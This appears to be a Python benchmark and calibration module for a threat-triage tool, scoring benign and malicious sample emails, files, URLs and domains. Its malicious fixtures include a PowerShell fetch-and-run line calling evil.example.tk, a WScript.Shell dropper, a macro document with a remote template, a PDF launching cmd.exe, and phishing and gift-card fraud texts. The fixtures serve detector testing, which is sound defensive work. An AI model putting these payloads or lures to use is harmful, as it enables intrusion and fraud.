"""Empirical scoring benchmark & calibration harness covering ALL artifact types."""

from __future__ import annotations

import base64
import io
import statistics
import zipfile
from dataclasses import dataclass
from email.message import EmailMessage
from typing import Any, Callable, Dict, List

from .config import RuntimeConfig
from .pipeline import triage_bytes, triage_indicator


@dataclass
class BenchmarkCase:
    case_id: str
    artifact_type: str
    label: str  # benign | malicious | unknown
    runner: Callable[[RuntimeConfig], Any]
    note: str = ""


def _eml(frm: str, subj: str, body: str, *, auth: str = "spf=pass; dkim=pass; dmarc=pass", reply_to: str = "", html: str = "") -> bytes:
    msg = EmailMessage()
    msg["From"] = frm
    msg["Subject"] = subj
    msg["Authentication-Results"] = f"mx.example.com; {auth}"
    if reply_to:
        msg["Reply-To"] = reply_to
    msg.set_content(body)
    if html:
        msg.add_alternative(html, subtype="html")
    return msg.as_bytes()


def _zip_bytes(entries: Dict[str, bytes]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        for name, raw in entries.items():
            zf.writestr(name, raw)
    return buf.getvalue()


def build_default_corpus() -> List[BenchmarkCase]:
    """Balanced, all-artifact benchmark corpus (email, binary, script, document, archive, url, domain, ip, hash)."""
    eicar = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
    b64_ps = base64.b64encode(b"IEX(New-Object Net.WebClient).DownloadString('http://evil.example.tk/p.ps1')").decode("ascii")

    return [
        # --- Emails (benign + phishing/BEC/anchor) ---
        BenchmarkCase("email_benign_work", "email", "benign", lambda c: triage_bytes(
            _eml("alex@company.org", "Tuesday sync notes", "Hi Sam, thanks for joining. I pushed the roadmap update to the repo."), "work.eml", c
        )),
        BenchmarkCase("email_benign_newsletter", "email", "benign", lambda c: triage_bytes(
            _eml("news@python.org", "Python Weekly Digest", "Read this week's articles on asyncio, typing, and packaging tools."), "digest.eml", c
        )),
        BenchmarkCase("email_mal_phish_pass_auth", "email", "malicious", lambda c: triage_bytes(
            _eml(
                "Microsoft Security <alert@partner-comp.com>",
                "URGENT: Account suspended within 24 hours!!",
                "Dear valued customer, unusual sign-in detected. Kindly verify your password immediately to avoid suspension. Click here to verify.",
            ), "phish1.eml", c
        )),
        BenchmarkCase("email_mal_bec_gift", "email", "malicious", lambda c: triage_bytes(
            _eml(
                "ceo@gmail.com",
                "Quick favor",
                "Are you available right now? I am in a meeting. Keep this confidential and do not call. Buy five Apple gift cards ASAP and send me your cell number.",
            ), "bec.eml", c
        )),
        BenchmarkCase("email_mal_anchor_spoof", "email", "malicious", lambda c: triage_bytes(
            _eml(
                "security@notify.com",
                "Action required: verify your account",
                "Please verify your account.",
                auth="spf=fail; dkim=fail; dmarc=fail",
                html='<p>Please <a href="https://evil.example.tk/login">https://paypal.com/verify</a></p>',
            ), "anchor.eml", c
        )),
        # --- Binaries ---
        BenchmarkCase("binary_benign_stub", "binary", "benign", lambda c: triage_bytes(
            b"\x7fELF" + b"\x02\x01\x01" + b"\x00" * 120, "clean_tool", c
        ), "Minimal benign ELF stub"),
        BenchmarkCase("binary_mal_pe_masquerade", "binary", "malicious", lambda c: triage_bytes(
            b"MZ" + b"\x00" * 58 + b"\x40\x00\x00\x00PE\x00\x00" + b"VirtualAllocEx WriteProcessMemory CreateRemoteThread URLDownloadToFile" + b"\x00" * 80,
            "invoice.pdf", c
        ), "PE masquerading as PDF with injection APIs"),
        BenchmarkCase("binary_mal_eicar", "binary", "malicious", lambda c: triage_bytes(eicar, "eicar.com", c)),
        # --- Scripts ---
        BenchmarkCase("script_benign_py", "script", "benign", lambda c: triage_bytes(
            b"def add(a: int, b: int) -> int:\n    return a + b\nprint(add(2, 3))\n", "math_util.py", c
        )),
        BenchmarkCase("script_benign_sh", "script", "benign", lambda c: triage_bytes(
            b"#!/bin/sh\necho \"Backup completed at $(date)\"\n", "notify.sh", c
        )),
        BenchmarkCase("script_mal_b64_ps", "script", "malicious", lambda c: triage_bytes(
            f"# wrapper\n$payload = '{b64_ps}'\n".encode(), "helper.ps1", c
        )),
        BenchmarkCase("script_mal_js_dropper", "script", "malicious", lambda c: triage_bytes(
            b"var s = new ActiveXObject('WScript.Shell'); s.Run('powershell -enc AAAA');", "open_me.pdf.js", c
        )),
        # --- Documents ---
        BenchmarkCase("doc_benign_ooxml", "document", "benign", lambda c: triage_bytes(
            _zip_bytes({"[Content_Types].xml": b"<Types/>", "word/document.xml": b"<w:document>Quarterly report summary</w:document>"}),
            "report.docx", c
        )),
        BenchmarkCase("doc_mal_ooxml_macro", "document", "malicious", lambda c: triage_bytes(
            _zip_bytes({
                "word/vbaProject.bin": b"\xd0\xcf\x11\xe0macro",
                "word/_rels/settings.xml.rels": b'<Relationships><Relationship TargetMode="External" Target="https://evil.example.tk/t.dotm"/></Relationships>',
                "word/document.xml": b"<w:document>Enable Content to view invoice</w:document>",
            }),
            "invoice.docm", c
        )),
        BenchmarkCase("doc_mal_pdf_js", "document", "malicious", lambda c: triage_bytes(
            b"%PDF-1.7\n1 0 obj << /OpenAction << /S /JavaScript /JS (app.alert(1)) >> /Launch (cmd.exe) >> endobj\n%%EOF\n",
            "statement.pdf", c
        )),
        # --- Archives ---
        BenchmarkCase("archive_benign_zip", "archive", "benign", lambda c: triage_bytes(
            _zip_bytes({"readme.txt": b"Project documentation and release notes for v1.0."}), "docs.zip", c
        )),
        BenchmarkCase("archive_mal_dropper_zip", "archive", "malicious", lambda c: triage_bytes(
            _zip_bytes({"../invoice.pdf.js": b"var s = new ActiveXObject('WScript.Shell'); s.Run('powershell -enc AAAA');"}),
            "bundle.zip", c
        )),
        # --- URLs ---
        BenchmarkCase("url_benign_docs", "url", "benign", lambda c: triage_indicator("https://docs.python.org/3/library/index.html", c)),
        BenchmarkCase("url_mal_phish", "url", "malicious", lambda c: triage_indicator("http://login@198.51.100.12/verify/account/signin", c)),
        # --- Domains ---
        BenchmarkCase("domain_benign", "domain", "benign", lambda c: triage_indicator("github.com", c)),
        BenchmarkCase("domain_mal_puny_tld", "domain", "malicious", lambda c: triage_indicator("xn--paypa1-secure-login.tk", c)),
        # --- Unknown / Zero-Evidence ---
        BenchmarkCase("hash_unknown", "hash", "unknown", lambda c: triage_indicator("a" * 64, c)),
        BenchmarkCase("ip_unknown", "ip", "unknown", lambda c: triage_indicator("203.0.113.10", c)),
    ]


def evaluate_scoring_mode(scoring_mode: str, *, mode: str = "triage") -> Dict[str, Any]:
    """Run the balanced benchmark offline for a single scoring mode."""
    cfg = RuntimeConfig(online=False, mode=mode, use_llm=False, scoring_mode=scoring_mode)
    corpus = build_default_corpus()
    rows: List[Dict[str, Any]] = []
    by_label: Dict[str, List[float]] = {"benign": [], "malicious": [], "unknown": []}
    by_type: Dict[str, List[Dict[str, Any]]] = {}

    fp = 0
    fn = 0
    benign_total = 0
    mal_total = 0

    for case in corpus:
        res = case.runner(cfg)
        by_label[case.label].append(res.risk_score)
        entry = {
            "case_id": case.case_id,
            "artifact_type": case.artifact_type,
            "label": case.label,
            "risk_score": round(res.risk_score, 2),
            "confidence": round(res.confidence, 3),
            "verdict": res.verdict,
        }
        rows.append(entry)
        by_type.setdefault(case.artifact_type, []).append(entry)
        if case.label == "benign":
            benign_total += 1
            if res.verdict in {"HIGH_RISK", "MALICIOUS"}:
                fp += 1
        elif case.label == "malicious":
            mal_total += 1
            if res.verdict in {"BENIGN", "LOW_RISK"}:
                fn += 1

    clean_med = statistics.median(by_label["benign"]) if by_label["benign"] else 0.0
    mal_med = statistics.median(by_label["malicious"]) if by_label["malicious"] else 0.0
    mal_high_plus = sum(1 for r in rows if r["label"] == "malicious" and r["verdict"] in {"HIGH_RISK", "MALICIOUS"})

    return {
        "scoring_mode": scoring_mode,
        "cases": len(rows),
        "benign_median": round(clean_med, 2),
        "malicious_median": round(mal_med, 2),
        "separation_gap": round(mal_med - clean_med, 2),
        "false_positives_high_plus": fp,
        "fpr": round(fp / max(1, benign_total), 3),
        "false_negatives_low_or_benign": fn,
        "fnr": round(fn / max(1, mal_total), 3),
        "malicious_recall_high_plus": round(mal_high_plus / max(1, mal_total), 3),
        "rows": rows,
        "by_type": by_type,
    }


def format_eval_report(summary: Dict[str, Any]) -> str:
    lines = [
        f"=== Evaluation: scoring_mode={summary['scoring_mode']} ({summary['cases']} cases across ALL artifact types) ===",
        f"  Benign median:    {summary['benign_median']:.2f} / 10.0",
        f"  Malicious median: {summary['malicious_median']:.2f} / 10.0",
        f"  Separation gap:   {summary['separation_gap']:.2f} pts",
        f"  FPR (HIGH/MAL):   {summary['fpr']*100:.1f}%  |  FNR (LOW/BEN): {summary['fnr']*100:.1f}%  |  Malicious Recall (HIGH+): {summary['malicious_recall_high_plus']*100:.1f}%",
        "",
        "  Case Results:",
    ]
    for r in summary["rows"]:
        lines.append(
            f"    [{r['label']:<9}] {r['artifact_type']:<8} {r['case_id']:<28} "
            f"risk={r['risk_score']:4.2f}  conf={r['confidence']*100:3.0f}%  {r['verdict']}"
        )
    return "\n".join(lines)


def evaluate_from_feedback(db_path=None) -> Dict[str, Any]:
    """Summarize analyst True Positive / False Positive labels from SQLite history."""
    from .storage import HistoryStore

    rows = HistoryStore(db_path).feedback_calibration_rows()
    tp = [r for r in rows if r["label"] == "true_positive"]
    fp = [r for r in rows if r["label"] == "false_positive"]
    slim_rows = [{k: v for k, v in r.items() if k != "report_json"} for r in rows[:50]]
    return {
        "total_labeled": len(rows),
        "true_positives": len(tp),
        "false_positives": len(fp),
        "precision": round(len(tp) / max(1, len(tp) + len(fp)), 3) if (tp or fp) else None,
        "tp_median_risk": round(statistics.median(r["risk_score"] for r in tp), 2) if tp else None,
        "fp_median_risk": round(statistics.median(r["risk_score"] for r in fp), 2) if fp else None,
        "rows": slim_rows,
    }


def compute_calibration_suggestions(db_path=None) -> Dict[str, Any]:
    """Analyze TP/FP feedback per signal source and suggest bounded weight/reliability tuning."""
    import json
    from .config import DEFAULT_SOURCE_RELIABILITY, SCORING_WEIGHTS_PATH, load_scoring_overrides
    from .storage import HistoryStore

    rows = HistoryStore(db_path).feedback_calibration_rows()
    summary = evaluate_from_feedback(db_path)
    source_stats: Dict[str, Dict[str, int]] = {}

    for r in rows:
        lbl = r.get("label")
        if lbl not in {"true_positive", "false_positive"}:
            continue
        try:
            rep = json.loads(r.get("report_json") or "{}")
        except json.JSONDecodeError:
            continue
        seen_in_scan = set()
        for s in (rep.get("signals") or []):
            if s.get("direction") != "malicious":
                continue
            src = str(s.get("source") or "").strip()
            if not src or src in seen_in_scan:
                continue
            seen_in_scan.add(src)
            st = source_stats.setdefault(src, {"tp": 0, "fp": 0})
            if lbl == "true_positive":
                st["tp"] += 1
            else:
                st["fp"] += 1

    current_overrides = load_scoring_overrides(SCORING_WEIGHTS_PATH)
    active_rel = dict(current_overrides.get("source_reliability") or {})
    suggestions: List[Dict[str, Any]] = []

    for src, st in sorted(source_stats.items(), key=lambda kv: -(kv[1]["tp"] + kv[1]["fp"])):
        total = st["tp"] + st["fp"]
        prec = st["tp"] / max(1, total)
        base = float(active_rel.get(src, DEFAULT_SOURCE_RELIABILITY.get(src, 0.70)))
        # Laplace-smoothed target reliability bounded strictly to [0.40, 0.96]
        smoothed = (st["tp"] + 1.5 * base) / (total + 1.5)
        suggested = round(max(0.40, min(0.96, smoothed)), 2)
        delta = round(suggested - base, 2)
        suggestions.append({
            "source": src,
            "tp": st["tp"],
            "fp": st["fp"],
            "precision": round(prec, 3),
            "current_reliability": round(base, 2),
            "suggested_reliability": suggested,
            "delta": delta,
            "actionable": total >= 2 and abs(delta) >= 0.04,
        })

    return {
        **summary,
        "weights_path": str(SCORING_WEIGHTS_PATH),
        "active_overrides": active_rel,
        "suggestions": suggestions,
    }


def apply_calibration_weights(source_overrides: Dict[str, float], path=None) -> Dict[str, Any]:
    """Persist bounded source_reliability overrides to scoring_weights.json."""
    import json
    from .config import SCORING_WEIGHTS_PATH, load_scoring_overrides

    target = path or SCORING_WEIGHTS_PATH
    cur = load_scoring_overrides(target)
    rel = dict(cur.get("source_reliability") or {})
    for k, v in source_overrides.items():
        val = round(max(0.40, min(0.96, float(v))), 2)
        rel[str(k)] = val
    cur["source_reliability"] = rel
    target.parent.mkdir(parents=True, exist_ok=True)
    target.write_text(json.dumps(cur, indent=2), encoding="utf-8")
    return cur


def reset_calibration_weights(path=None) -> bool:
    """Remove custom scoring_weights.json overrides and restore defaults."""
    from .config import SCORING_WEIGHTS_PATH

    target = path or SCORING_WEIGHTS_PATH
    if target.is_file():
        target.unlink()
        return True
    return False
